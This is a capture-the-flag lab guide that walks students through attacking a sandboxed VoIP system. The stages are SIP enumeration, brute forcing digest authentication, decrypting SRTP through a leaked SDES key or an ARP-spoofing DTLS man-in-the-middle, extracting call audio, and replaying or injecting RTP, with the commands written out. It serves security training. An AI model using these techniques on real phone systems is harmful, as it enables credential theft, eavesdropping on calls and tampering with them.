# Learning path & flag stages

Each stage maps to concrete tools on the two sandboxes built here. The flag
*values* and where they are planted (voicemail audio, AMI event, SIP header,
etc.) are defined on the **target** VM; this doc covers the attacker/dumper
actions that earn them.

| # | Stage | Box | Primary tools | What the student does |
|---|-------|-----|---------------|-----------------------|
| 1 | Recon | attacker | `nmap`, `svmap`, `sngrep` | Discover the SIP service on `.10`, fingerprint methods. |
| 2 | Enumeration + auth crack | attacker | `svwar`, `svcrack` | Enumerate valid extensions, brute the digest auth with a wordlist. |
| 3 | Traffic dump | dumper | `capture.sh` (tcpdump) | Record SIP + SRTP off the hub while a call happens → pcap. |
| 4 | CTI signaling analysis | dumper | `sip-summary.sh` (tshark) | Read SIP/SDP + AMI/ARI; find the SDES `a=crypto` key and spot that 121 uses DTLS. |
| 5a | Crack SRTP — **SDES (easy)** | attacker | `srtp-crack.sh`, `srtp-decrypt` | Lift the SDES key straight from SDP, decrypt SRTP → cleartext RTP. |
| 5b | Crack SRTP — **DTLS-SRTP (hard)** | attacker | `mitm/` (`arpspoof`, `dtls-keyexport`, `sip-mitm`) → `srtp-dtls-decrypt.sh` | Active on-path MITM: terminate DTLS on both legs, export keys, decrypt. |
| 6 | Extract the message | either | `extract-media.sh`; `transcribe.sh` (local STT) | RTP → WAV; the flag is spoken in the audio (transcribe offline, verify by ear). |
| 7 | Replay the message | attacker | `rtp-replay.py` | Resend captured SRTP verbatim, or inject fresh RTP, at the target. |

**Scoring:** 5a and 5b reach the same decrypted media two ways, so run them as
separate flags. 5b (real active MITM) is the harder path and carries **higher
points** than 5a (SDES key sitting in cleartext signaling). Per GhostHourSec, **every
realistic attacker technique that recovers the media is a valid solve** — guided
MITM (`run-mitm.sh`), fully manual MITM, or an account-access route — not just the
scripted one. Hints deduct points (see `docs/HINTS.md`).

> Note: the target sets `dtls_verify=no`, so the endpoint does not check the DTLS
> fingerprint at all — the on-path attacker can terminate DTLS directly and the
> SDP `a=fingerprint` rewrite (`sip-mitm.py`) is optional, not required.

## Suggested end-to-end run

```bash
# --- on the ATTACKER ---
/opt/ctf/sip-enum.sh 10.13.37.10 100-130         # stages 1-2

# --- on the DUMPER (start before a call is placed) ---
sudo systemctl start ctf-capture                 # stage 3
/opt/ctf/victim-call.sh both                     #   SDES(120->700) + DTLS(121->701)
#   (calls also fire automatically every 5 min via ctf-victim-call.timer)
sudo systemctl stop ctf-capture
/opt/ctf/sip-summary.sh /var/captures/lab-*.pcap # stage 4  (note the a=crypto key)

# --- copy the pcap to the attacker (offline: shared folder / scp over hub) ---
# stage 5a — EASY (SDES): key is in the SDP
/opt/ctf/srtp-crack.sh /path/lab.pcap ./out      # -> out/decrypted.pcap

# stage 5b — HARD (DTLS-SRTP, NO key leak): active on-path MITM
#   DTLS-SRTP can't be cracked passively (ECDHE). The real attack abuses the
#   unauthenticated cleartext SIP: get on-path, swap the SDP a=fingerprint to
#   your own cert, terminate DTLS on both legs, export each leg's SRTP key.
/opt/ctf/mitm/run-mitm.sh                        # guided walk-through of the steps
#   (arpspoof.py -> iptables REDIRECT -> sip-mitm.py -> dtls-keyexport.sh)
/opt/ctf/srtp-dtls-decrypt.sh /path/mitm.pcap --srtp-key <exported-b64> ./out

/opt/ctf/extract-media.sh ./out/decrypted.pcap ./out   # stage 6 -> out/stream-0.wav
/opt/ctf/transcribe.sh ./out/stream-0.wav              # offline local STT (verify by ear)

# replay (stage 7)
/opt/ctf/rtp-replay.py raw --pcap /path/lab.pcap --dst 10.13.37.10 --dport 10000
/opt/ctf/rtp-replay.py inject --wav ./out/stream-0.wav --dst 10.13.37.10 --dport 10000
```

> Moving the pcap between boxes: in `lab` mode there is no internet, but the
> hub still carries traffic, so `scp ctf@10.13.37.20:/var/captures/... .`
> between dumper and attacker works. (Flagged as an open choice in the thread —
> a 9p/virtfs shared folder is an alternative.)
